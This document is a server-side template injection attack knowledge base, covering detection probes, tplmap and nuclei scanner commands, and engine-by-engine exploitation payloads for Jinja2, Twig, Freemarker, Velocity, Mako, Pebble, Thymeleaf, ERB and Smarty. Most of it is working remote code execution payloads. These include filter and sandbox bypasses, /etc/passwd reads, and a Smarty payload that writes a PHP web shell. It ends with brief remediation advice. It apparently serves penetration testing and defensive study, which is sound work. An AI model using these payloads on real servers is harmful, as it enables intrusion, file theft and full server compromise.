# Server-Side Template Injection (SSTI) Attack Knowledge Base

## Overview

Server-Side Template Injection (SSTI) occurs when user input is embedded directly into a server-side template engine in an unsafe manner. Instead of being treated as data, the input is interpreted as template code, allowing attackers to execute arbitrary code on the server.

- **OWASP Classification**: A03:2021 - Injection
- **Common Targets**: Email templates, CMS systems, report generators, any feature that renders dynamic templates with user input
- **Severity**: Critical (CVSS 9.8)
- **Impact**: Remote code execution, file read/write, full server compromise
- **Common Engines**: Jinja2 (Python), Twig (PHP), Freemarker (Java), Velocity (Java), Mako (Python), Smarty (PHP), ERB (Ruby), Pebble (Java), Thymeleaf (Java)

## Detection Methods

### Manual Testing

1. **Polyglot probe**: Inject `${{<%[%'"}}%\` and observe for errors or unusual output
2. **Mathematical test**: Inject `{{7*7}}` or `${7*7}` and check if `49` appears in output
3. **Engine identification**: Use different syntax to identify the specific template engine

### Detection Decision Tree

```
Inject: {{7*7}}
├── Output: 49 → Jinja2, Twig, or similar
│   ├── Inject: {{7*'7'}}
│   │   ├── Output: 7777777 → Jinja2 (Python)
│   │   └── Output: 49 → Twig (PHP)
│   └── Inject: {{_self.env.display("id")}}
│       └── Twig confirmed
├── Output: ${7*7} → Try ${7*7}
│   └── Output: 49 → Freemarker, Velocity, or Thymeleaf
│       ├── Inject: ${class.getClass()} → Velocity
│       ├── Inject: <#assign x = 7*7>${x} → Freemarker
│       └── Inject: ${T(java.lang.Runtime)} → Thymeleaf (Spring EL)
└── Output: {{7*7}} literally → Not vulnerable to {{ }}, try other syntax
    ├── Inject: <%= 7*7 %> → ERB (Ruby)
    ├── Inject: #{7*7} → Pebble/Slim
    └── Inject: ${{7*7}} → Thymeleaf (alternative)
```

### Automated Detection

```bash
# tplmap - automated SSTI scanner
tplmap -u "http://target.com/page?name=test"

# tplmap - POST data
tplmap -u "http://target.com/page" -d "name=test"

# tplmap - get OS shell
tplmap -u "http://target.com/page?name=test" --os-shell

# Nuclei SSTI templates
nuclei -u "http://target.com" -t ssti/ -silent

# SSTImap (modern alternative)
sstimap -u "http://target.com/page?name=test"
```

### Judgment Criteria

- Mathematical expressions evaluated and result displayed
- Template syntax errors in response
- Different behavior for valid vs invalid template syntax
- Error messages revealing template engine name/version

## Exploitation Techniques

### Jinja2 (Python - Flask, Django)

```python
# Detection
{{7*7}}
{{7*'7'}}  # Returns 7777777

# Information disclosure
{{config}}
{{config.items()}}
{{self.__dict__}}
{{request.environ}}

# File read
{{''.__class__.__mro__[1].__subclasses__()}}
# Find subprocess.Popen or os._wrap_close in the list

# RCE - Method 1: Using os module via MRO
{{''.__class__.__mro__[1].__subclasses__()[INDEX].__init__.__globals__['os'].popen('id').read()}}

# RCE - Method 2: Using lipsum (Flask)
{{lipsum.__globals__['os'].popen('id').read()}}

# RCE - Method 3: Using cycler (Flask)
{{cycler.__init__.__globals__.os.popen('id').read()}}

# RCE - Method 4: Using joiner
{{joiner.__init__.__globals__['os'].popen('id').read()}}

# RCE - Method 5: Using namespace
{{namespace.__init__.__globals__.os.popen('id').read()}}

# RCE - Method 6: config (Flask)
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# RCE - Method 7: Using request object
{{request.application.__self__._get_data_for_json.__globals__['json'].JSONEncoder.default.__init__.__globals__['os'].popen('id').read()}}

# Bypass filters (no underscores)
{{lipsum|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}

# Bypass filters (no quotes) - using request
{{lipsum|attr(request.args.a)|attr(request.args.b)(request.args.c)|attr(request.args.d)()}}
# URL: ?a=__globals__&b=__getitem__&c=os&d=popen
```

### Twig (PHP - Symfony)

```php
# Detection
{{7*7}}
{{7*'7'}}  # Returns 49 (unlike Jinja2)

# Information
{{_self.env.display("id")}}
{{app.request.server.all|join(',')}}

# RCE - Twig 1.x
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# RCE - Twig 2.x/3.x
{{['id']|filter('system')}}
{{['id']|map('system')}}
{{['id','']|sort('system')}}
{{['id']|filter('exec')}}

# File read
{{'/'|file_excerpt(1,30)}}
{{source('/etc/passwd')}}
```

### Freemarker (Java)

```java
# Detection
${7*7}
<#assign x = 7*7>${x}

# RCE - Method 1: Execute
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

# RCE - Method 2: ObjectConstructor
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
${oc("java.lang.ProcessBuilder", ["id"]).start().inputStream.text}

# RCE - Method 3: JythonRuntime (if Jython available)
<#assign jr="freemarker.template.utility.JythonRuntime"?new()><@jr>import os; os.system("id")</@jr>

# File read
<#assign is=object?api.class.getResourceAsStream("/etc/passwd")>
${is.text}

# Newer Freemarker (sandbox bypass)
<#assign classloader=object?api.class.protectionDomain.classLoader>
<#assign owc=classloader.loadClass("freemarker.template.ObjectWrapper")>
<#assign dwf=owc.getField("DEFAULT_WRAPPER").get(null)>
<#assign ec=classloader.loadClass("freemarker.template.utility.Execute")>
${dwf.newInstance(ec,null)("id")}
```

### Velocity (Java)

```java
# Detection
$class.inspect("java.lang.Runtime")
#set($x = 7 * 7)$x

# RCE
#set($runtime = $class.inspect("java.lang.Runtime").type)
#set($getRuntime = $runtime.getMethod("getRuntime",null))
#set($invoke = $getRuntime.invoke(null,null))
#set($exec = $invoke.exec("id"))
$exec.waitFor()
#set($inputStream = $exec.getInputStream())
#set($scanner = $class.inspect("java.util.Scanner").type.getConstructor($class.inspect("java.io.InputStream").type).newInstance($inputStream))
$scanner.useDelimiter("\A").next()
```

### Mako (Python)

```python
# Detection
${7*7}

# RCE
${__import__("os").popen("id").read()}

# Using the module namespace
<%
import os
x = os.popen('id').read()
%>
${x}
```

### Pebble (Java)

```java
# Detection
{{7*7}}

# RCE
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd).inputStream.readAllBytes() %}
{{ (1).TYPE.forName('java.lang.String').constructors[0].newInstance(([bytes]).toArray()) }}
```

### Thymeleaf (Java - Spring)

```java
# Detection (URL path-based SSTI)
__${7*7}__

# RCE via Spring EL
__${T(java.lang.Runtime).getRuntime().exec('id')}__

# RCE in th:text attribute
${T(java.lang.Runtime).getRuntime().exec('id')}

# Using ProcessBuilder for output capture
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
```

### ERB (Ruby)

```ruby
# Detection
<%= 7*7 %>

# RCE
<%= system("id") %>
<%= `id` %>
<%= IO.popen('id').read %>

# File read
<%= File.read('/etc/passwd') %>
```

### Smarty (PHP)

```php
# Detection
{7*7}

# RCE - Smarty 3
{system('id')}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['c']); ?>",self::clearConfig())}

# RCE - via tags
{php}system('id');{/php}  # Only Smarty <3
```

## Verification Methods

1. **Confirm code execution**: Verify via mathematical expression output first, then OS commands
2. **Engine identification**: Identify the exact template engine and version
3. **Demonstrate impact**: Show file read or command execution capability
4. **Evidence collection**:
   - HTTP request with SSTI payload
   - HTTP response showing executed result
   - Template engine identification evidence
   - Command execution output

## Remediation Suggestions

### Quick Mitigations
- Implement WAF rules to block template syntax characters
- Use sandboxed template environments where available
- Restrict template engine features and built-in functions
- Never pass raw user input into template rendering

### Root Cause Fixes
- Treat user input as data, not template code (use template variables, not string concatenation)
- Use logic-less template engines (Mustache, Handlebars) where possible
- Enable template engine sandboxing (Jinja2 SandboxedEnvironment, Freemarker sandbox)
- Implement strict input validation rejecting template syntax characters
- Keep template engines updated to latest versions
- Audit code for template rendering with user-controlled input
